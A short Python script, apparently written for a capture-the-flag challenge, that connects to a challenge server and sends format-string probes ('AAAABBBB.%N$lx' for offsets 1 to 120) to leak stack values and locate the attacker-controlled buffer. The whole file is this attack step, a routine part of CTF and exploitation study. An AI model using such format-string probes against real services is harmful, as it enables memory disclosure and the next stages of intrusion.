#!/usr/bin/env python3
import socket
import re

HOST = "challs.scriptsorcerers.xyz"
PORT = 10031

def recv_until(sock, token=b"Enter input: ", timeout=3):
    sock.settimeout(timeout)
    data = b""
    while token not in data:
        chunk = sock.recv(4096)
        if not chunk:
            break
        data += chunk
    return data

def one(payload: bytes):
    s = socket.create_connection((HOST, PORT), timeout=5)
    banner = recv_until(s)
    s.sendall(payload + b"\n")
    out = recv_until(s)
    s.close()
    return out.replace(b"Enter input: ", b"").strip()

# 0x4141414142424242 = AAAABBBB / BBBBAAAA depending alignment/endian view
for i in range(1, 121):
    payload = f"AAAABBBB.%{i}$lx".encode()
    try:
        out = one(payload)
        print(f"{i:03d}: {out.decode(errors='replace')}")
    except Exception as e:
        print(f"{i:03d}: ERR {e}")